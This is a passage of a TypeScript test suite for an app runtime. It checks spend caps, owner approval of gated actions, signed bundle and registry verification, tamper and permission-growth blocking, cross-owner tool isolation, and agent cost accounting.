      assert.equal(runtime.storage.kvGet<{ positions: Record<string, { quantity: number }> }>('alice', 'stock-desk', 'paper_book')?.positions.AAPL?.quantity, 20)
      assert.equal((await runtime.invokeGatedAction({
        owner: 'alice', appId: 'stock-desk', actionId: 'close_position', caller: 'app_ui', args: { symbol: 'AAPL', quantity: 500, limitPrice: 180 },
      })).outcome, 'denied') // $90,000 > $50,000 per-action paper cap!
      const closeReq = await runtime.invokeGatedAction({
        owner: 'alice', appId: 'stock-desk', actionId: 'close_position', caller: 'app_ui', args: { symbol: 'AAPL', quantity: 10, limitPrice: 100 },
      })
      const closeOk = await runtime.decideAction({ owner: 'alice', appId: 'stock-desk', actionLogId: closeReq.actionLogId, decision: 'approve' })
      assert.equal(closeOk.outcome, 'executed')
      assert.equal(runtime.storage.getAction('alice', closeReq.actionLogId)?.amount, 1000)

      // M12: Stock Desk 500ms tick worker STILL idle-stops cleanly with zero external subscribers!
      const idleEnd = Date.now() + 1_800
      while (Date.now() < idleEnd && runtime.processHost.getStatus('stock-desk').state !== 'idle_stopped') await sleep(35)
      assert.equal(runtime.processHost.getStatus('stock-desk').state, 'idle_stopped')

      // B1 (concurrent immediate silent_auto spend cap): two concurrent $60 executions against $100 daily cap -> ONLY 1 executes!
      const spendAppFiles = buildStarterAppFiles({
        id: 'spend-race', name: 'Spend Race', prompt: 'Tests atomic immediate cap',
        actions: [
          { id: 'paper_fast', title: 'Fast Paper', description: 'Immediate paper', kind: 'financial_order', defaultAutonomy: 'silent_auto', monetary: { risk: 'paper_trade', involvesMoney: false, tradingMode: 'paper_simulation', currency: 'USD', maxAmountPerAction: 80, maxDailyAmount: 100 }, inputJsonSchema: { type: 'object', properties: { amount: { type: 'number' } } }, exposeToChief: true },
          { id: 'undo_write', title: 'Undo Write', description: 'Auto undo', kind: 'local_state', defaultAutonomy: 'auto_undo', monetary: { risk: 'normal', involvesMoney: false, tradingMode: 'none' }, inputJsonSchema: { type: 'object', properties: {} }, exposeToChief: true },
          { id: 'normal_capped', title: 'Normal Capped', description: 'Non-paper bounded', kind: 'local_state', defaultAutonomy: 'silent_auto', monetary: { risk: 'normal', involvesMoney: false, tradingMode: 'none', currency: 'USD', maxDailyAmount: 100 }, inputJsonSchema: { type: 'object', properties: { amount: { type: 'number' } } }, exposeToChief: false },
          { id: 'ext_silent', title: 'External Silent', description: 'OutboundGate approval parity', kind: 'external_write', defaultAutonomy: 'silent_auto', monetary: { risk: 'normal', involvesMoney: false, tradingMode: 'none' }, inputJsonSchema: { type: 'object', properties: {} }, exposeToChief: true },
          { id: 'ask_drift', title: 'Ask Drift', description: 'Snapshot drift test', kind: 'external_write', defaultAutonomy: 'ask', monetary: { risk: 'normal', involvesMoney: false, tradingMode: 'none' }, inputJsonSchema: { type: 'object', properties: {} }, exposeToChief: true },
        ],
      })
      await createApproved(runtime, { id: 'spend-race', name: 'Spend Race', prompt: 'Init', files: spendAppFiles })
      const [s1, s2] = await Promise.all([
        runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'paper_fast', caller: 'app_ui', args: { notional: 10, totalAmount: 60 } }),
        runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'paper_fast', caller: 'app_ui', args: { notional: 10, totalAmount: 60 } }),
      ])
      assert.equal([s1, s2].filter((r) => r.outcome === 'executed').length, 1)
      // #137: Owner-authored external_write with silent_auto exposed to Chief MUST respect OutboundGate redlines/approval caps!
      const extSilentRes = await runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'ext_silent', caller: 'chief', args: {} })
      assert.equal(extSilentRes.outcome, 'pending_owner_approval')
      // #1: Non-paper bounded action (`involvesMoney: false`) enforces daily cap too!
      const [n1, n2] = await Promise.all([
        runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'normal_capped', caller: 'app_ui', args: { amount: 60 } }),
        runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'normal_capped', caller: 'app_ui', args: { amount: 60 } }),
      ])
      assert.equal([n1, n2].filter((r) => r.outcome === 'executed').length, 1)
      // #2 & #3: Constructing a second AppActionGate AND calling recoverInterruptedExecutions() never clobber another live gate's executing lease!
      const liveExec = runtime.storage.recordAction({
        owner: 'alice', appId: 'spend-race', actionId: 'normal_capped', caller: 'app_ui', outcome: 'executing',
        simulatedPaper: false, involvesMoney: false, amount: 10, day: '2026-12-24', args: {},
        result: { _execLease: { pid: process.pid, gateId: 'live-g', startedAt: clock.now().getTime() } }, nowMs: clock.now().getTime(),
      })
      const secondGate = new AppActionGate({ owner: 'alice', storage: runtime.storage, processHost: runtime.processHost })
      assert.equal(secondGate.recoverInterruptedExecutions(), 0)
      assert.equal(runtime.storage.getAction('alice', liveExec.actionLogId)?.outcome, 'executing')
      secondGate.close()
      runtime.storage.updateActionOutcome('alice', liveExec.actionLogId, 'denied', { done: true }, { expectedOutcome: 'executing' })

      // B2 & #3 & #10: Snapshot drift (incl. un-reconciled disk edit) + null binding fail closed; rejecting pending works even when app disabled!
      const driftPending = await runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'ask_drift', caller: 'app_ui', args: {} })
      const cssFile = join(runtime.getApp('spend-race')!.directoryPath, 'ui/styles.css')
      const origCss = readFileSync(cssFile, 'utf8')
      writeFileSync(cssFile, origCss + '\n/* disk-edit-unreconciled */')
      assert.equal((await runtime.decideAction({ owner: 'alice', appId: 'spend-race', actionLogId: driftPending.actionLogId, decision: 'approve' })).outcome, 'denied')
      writeFileSync(cssFile, origCss)
      const orphanPending = await runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'ask_drift', caller: 'app_ui', args: {} })
      await runtime.disableApp('spend-race')
      assert.equal((await runtime.decideAction({ owner: 'alice', appId: 'spend-race', actionLogId: orphanPending.actionLogId, decision: 'reject' })).outcome, 'denied')
      await runtime.enableApp('spend-race')

      // M2 & #11: Restart with fresh OutboundGate recovers; missing OutboundGate fails closed on persisted outboundIntentId!
      const persistedUndo = await runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'undo_write', caller: 'app_ui', args: { tag: 'across-restart' } })
      const persistedAsk = await runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'ask_drift', caller: 'app_ui', args: { tag: 'ask-restart' } })
      const noGateAsk = await runtime.invokeGatedAction({ owner: 'alice', appId: 'spend-race', actionId: 'ask_drift', caller: 'app_ui', args: { tag: 'no-gate' } })
      await runtime.close()

      const noGateRt = new DirectoryAppRuntime({ owner: 'alice', stateDir: join(tmp, 'state'), db: store.rawDb, nowMs: () => clock.now().getTime(), sandboxMode: SANDBOX_MODE })
      try {
        assert.equal((await noGateRt.decideAction({ owner: 'alice', appId: 'spend-race', actionLogId: noGateAsk.actionLogId, decision: 'approve' })).outcome, 'denied')
      } finally { await noGateRt.close() }

      const freshRuntime = new DirectoryAppRuntime({
        owner: 'alice', stateDir: join(tmp, 'state'), db: store.rawDb, outboundGate: makeOutboundGate(store.rawDb, clock),
        nowMs: () => clock.now().getTime(), sandboxMode: SANDBOX_MODE, autoUndoWindowMs: 120,
      })
      try {
        const recEnd = Date.now() + 2_000
        while (Date.now() < recEnd) {
          const cur = freshRuntime.storage.getAction('alice', persistedUndo.actionLogId)?.outcome
          if (cur === 'executed' || cur === 'denied') break
          await sleep(30)
        }
        assert.equal(freshRuntime.storage.getAction('alice', persistedUndo.actionLogId)?.outcome, 'executed')
        const askAfterRestart = await freshRuntime.decideAction({ owner: 'alice', appId: 'spend-race', actionLogId: persistedAsk.actionLogId, decision: 'approve' })
        assert.equal(askAfterRestart.outcome, 'executed')
      } finally { await freshRuntime.close() }
    } finally { await runtime.close(); store.close(); rmSync(tmp, { recursive: true, force: true }) }
  })

  it('signature security (inline PEM, M1 allowKeyFilePath=false), signed tamper suspension (/files/, reload_error), and custom registry', async () => {
    const tmp = mkdtempSync(join(tmpdir(), 'plan9-sig-'))
    const { store, clock } = makeCoreFixture(tmp)
    const runtime = new DirectoryAppRuntime({ owner: 'alice', stateDir: join(tmp, 'state'), db: store.rawDb, nowMs: () => clock.now().getTime(), sandboxMode: SANDBOX_MODE })
    try {
      const { privateKey, publicKey } = generateKeyPairSync('ed25519')
      const privPem = privateKey.export({ type: 'pkcs8', format: 'pem' }).toString()
      const pubPem = publicKey.export({ type: 'spki', format: 'pem' }).toString()
      const pkgPath = join(tmp, 'stock-desk.supamecpkg'); const pubPath = join(tmp, 'pub.pem'); writeFileSync(pubPath, pubPem)
      const exported = exportAppBundle({ appDir: join(REPO_ROOT, 'apps/stock-desk'), privateKeyPemOrPath: privPem, outputPath: pkgPath })
      assert.equal((await loadAndVerifyAppBundle(pkgPath, pubPem)).trustedByPinnedKey, true)
      await assert.rejects(() => loadAndVerifyAppBundle(pkgPath, pubPath), /inline Ed25519 public key PEM/i)
      assert.equal((await loadAndVerifyAppBundle(pkgPath, pubPath, { allowLocalFile: true, allowKeyFilePath: true })).trustedByPinnedKey, true)
      const raw = JSON.parse(readFileSync(pkgPath, 'utf8'))
      const tamperedFile = structuredClone(raw); tamperedFile.files[0].contentBase64 = Buffer.from('evil').toString('base64')
      assert.throws(() => verifyAppBundleBuffer(JSON.stringify(tamperedFile), pubPem), /integrity mismatch/i)
      const pathInject = structuredClone(raw); pathInject.publisherPublicKeyPem = pubPath
      assert.throws(() => verifyAppBundleBuffer(JSON.stringify(pathInject)), /inline Ed25519 public key PEM/i)
      const { install } = await runtime.installFromBundle({ source: pkgPath, approvedDigest: exported.snapshotSha256, trustedPublicKeyPemOrPath: pubPem, allowLocalFile: true })
      assert.equal(install.provenance, 'signed_package')
      assert.equal((await callAppsRoute(runtime, 'GET', '/api/apps/v2/stock-desk/files/%E0%A4%A')).status, 400)
      writeFileSync(join(install.directoryPath, 'app.json'), '{not-valid-json')
      const ev = await runtime.hotReloader.reconcile('stock-desk', ['app.json'])
      assert.equal(ev?.type, 'integrity_mismatch'); assert.equal(runtime.getApp('stock-desk')?.enabled, false)
      assert.equal((await callAppsRoute(runtime, 'GET', '/api/apps/v2/stock-desk/files/ui/styles.css')).status, 409)
      const regPath = join(tmp, 'custom-registry.json')
      const signedReg = signRegistryIndex({
        protocol: 'supamec.registry.v1', registryId: 'custom-tap', name: 'Custom Tap', description: 'Tap', updatedAtIso: '2026-12-24T10:00:00.000Z',
        entries: [{ kind: 'app', id: 'stock-desk', name: 'Stock Desk', version: '1.0.0', author: 'SupaMec', description: 'Stock desk', category: 'finance', tags: ['stocks'], tabsCount: 3, permissionsSummary: ['agent:scoped'], monetaryRisk: 'live_ask_every_time', snapshotSha256: exported.snapshotSha256, bundledDir: 'apps/stock-desk' }],
      }, privPem)
      writeFileSync(regPath, JSON.stringify(signedReg))
      const src = runtime.registry.addRegistrySource({ name: 'Custom Tap', url: regPath, publicKeyPem: pubPem, allowLocalFile: true })
      await runtime.registry.refreshRegistrySource(src.registryId, { allowLocalFile: true })
      assert.equal(runtime.registry.browse({ registryId: 'custom-tap' }).length, 1)
      const badReg = structuredClone(signedReg); badReg.entries[0]!.description = 'Injected'
      assert.throws(() => verifySignedRegistryIndex(badReg, pubPem), /Invalid registry Ed25519 signature/i)
    } finally { await runtime.close(); store.close(); rmSync(tmp, { recursive: true, force: true }) }
  })

  it('E2E lifecycle + B3/B4/B6/M3/M4/M6/M7/M9/M15: multi-owner Chief tools, host agent caps/decide(), grant rollback, disk snapshot isolation, loader approval & Guest SDK ready()', async () => {
    const tmp = mkdtempSync(join(tmpdir(), 'plan9-e2e-'))
    const { store: storeA, clock, outboundGate, usageLedger, toolPlane, inbox } = makeCoreFixture(tmp, 'alice')
    const { store: storeB } = makeCoreFixture(tmp, 'bob')
    const runtimeA = new DirectoryAppRuntime({
      owner: 'alice', stateDir: join(tmp, 'state-a'), db: storeA.rawDb, outboundGate, toolPlane,
      inboxPort: inbox.port, usageLedger, nowMs: () => clock.now().getTime(), sandboxMode: SANDBOX_MODE, hotReloadDebounceMs: 60,
      agentRunner: async ({ mode, rubricSpec }) => {
        await sleep(25)
        if (mode === 'decide' && rubricSpec) {
          return { decision: { specId: rubricSpec.specId, rubricVersion: rubricSpec.rubricVersion, modelId: 'mock', latencyMs: 1, answersByItem: {} }, inputTokens: 50, outputTokens: 20, costUsd: 0.01 }
        }
        return { text: 'Scoped brief', inputTokens: 100, outputTokens: 100, costUsd: 0.3 }
      },
    })
    const runtimeB = new DirectoryAppRuntime({
      owner: 'bob', stateDir: join(tmp, 'state-b'), db: storeB.rawDb, toolPlane,
      nowMs: () => clock.now().getTime(), sandboxMode: SANDBOX_MODE,
    })

    try {
      // B4: Chief modify_app tool schema MUST NOT accept approvePermissionGrowth!
      const modifySchema = toolPlane.get('modify_app')!.inputSchema
      assert.equal(modifySchema.safeParse({ appId: 'my-tracker', prompt: 'x', approvePermissionGrowth: true }).success, false)

      const trackerFiles = buildStarterAppFiles({
        id: 'my-tracker', name: 'My Tracker', prompt: 'Track AAPL',
        tabs: [{ id: 'watch', title: 'Watch' }, { id: 'orders', title: 'Orders' }],
        permissions: { agent: { enabled: true, maxTokensPerHour: 350, maxCostUsdPerDay: 0.5 }, notifications: true },
        actions: [{
          id: 'sell_paper', title: 'Sell Paper', description: 'Sell', kind: 'local_state', defaultAutonomy: 'silent_auto',
          monetary: { risk: 'paper_trade', involvesMoney: false, tradingMode: 'paper_simulation', currency: 'USD' },
          inputJsonSchema: { type: 'object', properties: { symbol: { type: 'string' } } }, exposeToChief: true,
        }],
      })
      await createApproved(runtimeA, { id: 'my-tracker', name: 'My Tracker', prompt: 'Track', files: trackerFiles })
      const bobFiles = { ...trackerFiles, 'app.json': trackerFiles['app.json']!.replace('"My Tracker"', '"Bob Tracker"') }
      await createApproved(runtimeB, { id: 'my-tracker', name: 'Bob Tracker', prompt: 'Track', files: bobFiles })

      // B6 & #8: Multi-owner UnifiedToolPlane routes BOTH app actions AND builder tools (`preview_app`) strictly by ctx.owner!
      const toolName = canonicalAppToolName('my-tracker', 'sell_paper')
      await toolPlane.get(toolName)!.execute({ symbol: 'ALICE_ONLY' }, { runId: 'r1', owner: 'alice' })
      await toolPlane.get(toolName)!.execute({ symbol: 'BOB_ONLY' }, { runId: 'r2', owner: 'bob' })
      assert.equal((runtimeA.storage.kvGet<Array<{ symbol: string }>>('alice', 'my-tracker', 'items') ?? [])[0]?.symbol, 'ALICE_ONLY')
      assert.equal((runtimeB.storage.kvGet<Array<{ symbol: string }>>('bob', 'my-tracker', 'items') ?? [])[0]?.symbol, 'BOB_ONLY')
      await assert.rejects(async () => toolPlane.get(toolName)!.execute({}, { runId: 'r3', owner: 'eve' }), /Cross-owner app tool execution denied/i)
      const prevA = await toolPlane.get('preview_app')!.execute({ appId: 'my-tracker' }, { runId: 'p1', owner: 'alice' }) as { name: string }
      const prevB = await toolPlane.get('preview_app')!.execute({ appId: 'my-tracker' }, { runId: 'p2', owner: 'bob' }) as { name: string }
      assert.equal(prevA.name, 'My Tracker'); assert.equal(prevB.name, 'Bob Tracker')
      await assert.rejects(async () => toolPlane.get('preview_app')!.execute({ appId: 'my-tracker' }, { runId: 'p3', owner: 'eve' }), /Cross-owner builder tool/i)

      // Real fs.watch hot-reload (<2s) + SSE `event: data` + HTTP export
      const reloads: number[] = []
      const unsub = runtimeA.subscribeAllEvents('my-tracker', null, (ev) => { if (ev.type === 'hot_reload') reloads.push(ev.event.revision) })
      const htmlPath = join(runtimeA.getApp('my-tracker')!.directoryPath, 'ui/index.html')
      writeFileSync(htmlPath, readFileSync(htmlPath, 'utf8') + '\n<!-- live -->')
      const waitReload = Date.now() + 2_000
      while (reloads.length === 0 && Date.now() < waitReload) await sleep(35)
      assert.ok(reloads.length >= 1)
      unsub()
      const sseRes = await callAppsRoute(runtimeA, 'GET', '/api/apps/v2/my-tracker/events', undefined, 500)
      assert.ok(sseRes.text.includes('event: ready') && sseRes.text.includes('event: data'))

      // M3 & M4: Missing stagedDir leaves grant 'pending' (NOT 'approved'); unapproved disk permission growth blocks render & spawn!
      const baseManifest = runtimeA.getApp('my-tracker')!.manifest
      await runtimeA.modifyApp({
        appId: 'my-tracker', prompt: 'Grow',
        files: { 'app.json': JSON.stringify({ ...baseManifest, permissions: { ...baseManifest.permissions, egressDomains: ['a.example.com'] } }) },
      })
      const g1 = runtimeA.storage.listPermissionRequests('alice', 'my-tracker', 'pending')[0]!
      rmSync(g1.stagedDir!, { recursive: true, force: true })
      await assert.rejects(() => runtimeA.decidePermissionRequest({ owner: 'alice', appId: 'my-tracker', grantId: g1.grantId, approve: true }), /no longer available/i)
      assert.equal(runtimeA.storage.getPermissionRequest('alice', g1.grantId)?.status, 'pending')

      const origAppJson = readFileSync(join(runtimeA.getApp('my-tracker')!.directoryPath, 'app.json'), 'utf8')
      writeFileSync(join(runtimeA.getApp('my-tracker')!.directoryPath, 'app.json'), JSON.stringify({ ...baseManifest, permissions: { ...baseManifest.permissions, egressDomains: ['sneaky.example.com'] } }))
      assert.throws(() => runtimeA.renderTabSurface('my-tracker'), /unapproved permission growth/i)
      await assert.rejects(() => runtimeA.wakeAppProcess('my-tracker', 'open_ui'), /unapproved permission growth/i)
      writeFileSync(join(runtimeA.getApp('my-tracker')!.directoryPath, 'app.json'), origAppJson)

      // #5, #6, #17, #20 & M9: Invalid decision STILL bills cost & leaves 0 pending UsageLedger tickets; uncapped port rejected pre-dispatch on tight cap; capped port receives maxOutputTokens & accepts hostValidatedMs!
      const rubric: TypedDecisionSpec = {
        specId: 'sp1', purpose: 'wake_filter', rubricVersion: '1',
        items: [{ itemId: 'i1', sourceRef: 'ref:a/b/c/1', text: 'AAPL dropped 10%', trusted: true }],
        questions: {
          urgent: { kind: 'boolean', criteria: { yes: 'y', no: 'n' }, requireEvidenceQuote: 'when_yes' },
          when: { kind: 'proposed_datetime', instructions: 'ISO time', referenceNowIso: '2026-12-24T10:00:00Z', timeZone: 'UTC' },
        },
      }
      await assert.rejects(() => runtimeA.invokeScopedAgent({ owner: 'alice', appId: 'my-tracker', mode: 'decide', rubricSpec: rubric }), /Invalid TypedDecisionResult/i)
      assert.ok(runtimeA.storage.getDailyAgentCostUsd('alice', 'my-tracker', '2026-12-24') >= 0.01, 'Invalid decision must still bill cost')
      assert.equal((storeA.rawDb.prepare("SELECT COUNT(*) c FROM model_usage WHERE outcome = 'pending'").get() as { c: number }).c, 0)
      const conc = await Promise.allSettled([
        runtimeA.invokeScopedAgent({ owner: 'alice', appId: 'my-tracker', prompt: 'c1' }),
        runtimeA.invokeScopedAgent({ owner: 'alice', appId: 'my-tracker', prompt: 'c2' }),
      ])
      assert.equal(conc.filter((r) => r.status === 'fulfilled').length, 1)

      const unpricedRunner = createHostScopedAgentRunner({ model: 'unpriced-local', async generate() { return { text: 'hi' } as never } })!
      await assert.rejects(() => unpricedRunner({ owner: 'alice', appId: 'my-tracker', mode: 'ask', prompt: 'hi', maxTokensRemaining: 500, maxCostUsdRemaining: 0.5 }), /no UsageLedger or pricing tariff/i)
      let uncappedCalls = 0
      const uncappedTight = createHostScopedAgentRunner({ modelPort: { model: 'gpt-4o-mini', async generate() { uncappedCalls++; return { text: 'x' } as never } } })!
      await assert.rejects(() => uncappedTight({ owner: 'alice', appId: 'my-tracker', mode: 'ask', prompt: 'hi', maxTokensRemaining: 200, maxCostUsdRemaining: 0.0002 }), /does not enforce maxOutputTokens/i)
      assert.equal(uncappedCalls, 0)
      let receivedCap = 0
      const cappedRunner = createHostScopedAgentRunner({
        enforcesMaxOutputTokens: true, usageLedger,
        modelPort: {
          model: 'gpt-4o-mini',
          async generate(req) {
            receivedCap = Number((req as unknown as { maxOutputTokens?: number }).maxOutputTokens ?? 0)
            // R5 #7: Mixed measured ($0.004) + unpriced (NULL) retry rows must preserve $0.004 + price unpriced row!
            const p = req.usageContext!.purpose
            usageLedger.begin({ provider: 'p1', model: 'gpt-5', sourceKind: 'metered', context: { origin: 'owner', purpose: p } }).settle('failed', { kind: 'measured', input: 100, output: 50, cached: 0, costUsd: 0.004 })
            usageLedger.begin({ provider: 'p2', model: 'gpt-4o-mini', sourceKind: 'metered', context: { origin: 'owner', purpose: p } }).settle('ok', { kind: 'measured', input: 100, output: 50, cached: 0 })
            return { answersByItem: { i1: {
              urgent: { kind: 'boolean', value: true, probabilityYes: 0.9, citations: [{ itemId: 'i1', quote: 'AAPL dropped' }] },
              when: { kind: 'proposed_datetime', proposedIso: '2026-12-25T10:00:00Z', hostValidatedMs: Date.parse('2026-12-25T10:00:00Z'), citations: [] },
            } } } as never
          },
        },
        pricing: { inputPerMillionUsd: 0.15, outputPerMillionUsd: 0.6 },
      })!
      const validDec = await cappedRunner({ owner: 'alice', appId: 'my-tracker', mode: 'decide', rubricSpec: rubric, maxTokensRemaining: 500, maxCostUsdRemaining: 0.5 })
      assert.equal(validDec.decision?.specId, 'sp1'); assert.ok(receivedCap > 0 && receivedCap <= 500); assert.ok((validDec.costUsd ?? 0) > 0.004)

      // #1/#6/#7/#14/#15: Pending V2 discovery refuses bypass; updated disk digest approved via approvedV2Digests persists new snapshotSha256 without duplicate grants; remount keeps Chief tools!
      const pluginsDirB = join(tmp, 'plugins-b'); mkdirSync(pluginsDirB, { recursive: true })
      const mountedStock = join(pluginsDirB, 'stock-desk'); cpSync(join(REPO_ROOT, 'apps/stock-desk'), mountedStock, { recursive: true })
      const loaderB = new ScenarioLoader({ pluginsDir: pluginsDirB, directoryAppRuntime: runtimeB, owner: 'bob' })
      assert.equal((await loaderB.loadPack(mountedStock)).enabled, false)
      await assert.rejects(() => runtimeB.enableApp('stock-desk'), /awaits initial owner approval/i)
      const unified = new ExtensionRegistry({ directoryApps: runtimeB, appMarket: new AppMarket({ owner: 'bob', stateDir: join(tmp, 'state-b'), onInvalid: () => {} }), scenarioLoader: loaderB })
      await assert.rejects(() => unified.setEnabled('directory_app_v2', 'stock-desk', true), /awaits initial owner approval/i)
      const loaderB2 = new ScenarioLoader({ pluginsDir: pluginsDirB, directoryAppRuntime: runtimeB, owner: 'bob' })
      assert.equal((await loaderB2.loadPack(mountedStock)).enabled, false)
      assert.equal(runtimeB.storage.listPermissionRequests('bob', 'stock-desk', 'pending').length, 1)
      await assert.rejects(() => loaderB2.enablePack('stock-desk'), /requires explicit approvedDigest/i)
      // R5 #1 & #6: Disk edit while awaiting_owner_approval + rediscovery with approvedV2Digests activates & persists updated snapshotSha256!
      writeFileSync(join(mountedStock, 'ui/styles.css'), readFileSync(join(mountedStock, 'ui/styles.css'), 'utf8') + '\n/* updated-before-approve */')
      const updatedStockSha = validateAppDirectory(mountedStock).snapshotSha256
      const loaderB3 = new ScenarioLoader({ pluginsDir: pluginsDirB, directoryAppRuntime: runtimeB, owner: 'bob', approvedV2Digests: { 'stock-desk': updatedStockSha } })
      assert.equal((await loaderB3.loadPack(mountedStock)).enabled, true)
      assert.equal(runtimeB.getApp('stock-desk')?.snapshotSha256, updatedStockSha)
      assert.ok(toolPlane.get(canonicalAppToolName('stock-desk', 'place_paper_order')), 'Remount must preserve Chief tools')
      assert.equal(unified.listAll().filter((e) => e.id === 'stock-desk').length, 1)
      await unified.setEnabled('directory_app_v2', 'stock-desk', false)
      await loaderB3.loadPack(mountedStock)
      assert.equal(runtimeB.getApp('stock-desk')?.enabled, false)
      const m = JSON.parse(readFileSync(join(mountedStock, 'app.json'), 'utf8'))
      writeFileSync(join(mountedStock, 'app.json'), JSON.stringify({ ...m, permissions: { ...m.permissions, egressDomains: ['extra.example.com'] } }))
      await assert.rejects(() => loaderB3.loadPack(mountedStock), /unapproved permission growth/i)
      assert.equal(loaderB3.listPacks().length, 1)
      assert.equal(await loaderB3.unloadPack('stock-desk'), true)
      await loaderB.closeAll(); await loaderB2.closeAll(); await loaderB3.closeAll()

      // M10 rollback + M15 Guest SDK ready() rejecting on early tool-input + failed ui/initialize
      const txDest = join(tmp, 'tx-d'); const txSrc = join(tmp, 'tx-s')
      mkdirSync(txDest); writeFileSync(join(txDest, 'v.txt'), 'v1'); mkdirSync(txSrc); writeFileSync(join(txSrc, 'v.txt'), 'v2')
      await assert.rejects(() => withTransactionalDirectoryReplace(txSrc, txDest, async () => { throw new Error('boom') }), /boom/)
      assert.equal(readFileSync(join(txDest, 'v.txt'), 'utf8'), 'v1')

      const listeners = new Set<(ev: MessageEvent) => void>()
      const origAdd = globalThis.addEventListener; const origRem = globalThis.removeEventListener
      globalThis.addEventListener = ((t: string, fn: (ev: MessageEvent) => void) => { if (t === 'message') listeners.add(fn) }) as typeof globalThis.addEventListener
      globalThis.removeEventListener = ((t: string, fn: (ev: MessageEvent) => void) => { if (t === 'message') listeners.delete(fn) }) as typeof globalThis.removeEventListener
      const fakeParent = {
        postMessage(msg: { id?: number; method?: string }) {
          if (msg.method === 'ui/initialize' && typeof msg.id === 'number') {
            queueMicrotask(() => {
              for (const fn of listeners) fn({ source: fakeParent, data: { jsonrpc: '2.0', method: 'ui/notifications/tool-input', params: { arguments: { appId: 'x' } } } } as unknown as MessageEvent)
              for (const fn of listeners) fn({ source: fakeParent, data: { jsonrpc: '2.0', id: msg.id, error: { code: -32000, message: 'init_denied' } } } as unknown as MessageEvent)
            })
          }
        },
      }
      try {
        const guest = createAppSdk({ targetWindow: fakeParent as unknown as Window, rpcTimeoutMs: 500 })
        await assert.rejects(() => guest.ready(), /init_denied/)
        guest.dispose()
      } finally { globalThis.addEventListener = origAdd; globalThis.removeEventListener = origRem }
    } finally { await runtimeA.close(); await runtimeB.close(); storeA.close(); storeB.close(); rmSync(tmp, { recursive: true, force: true }) }
  })
})
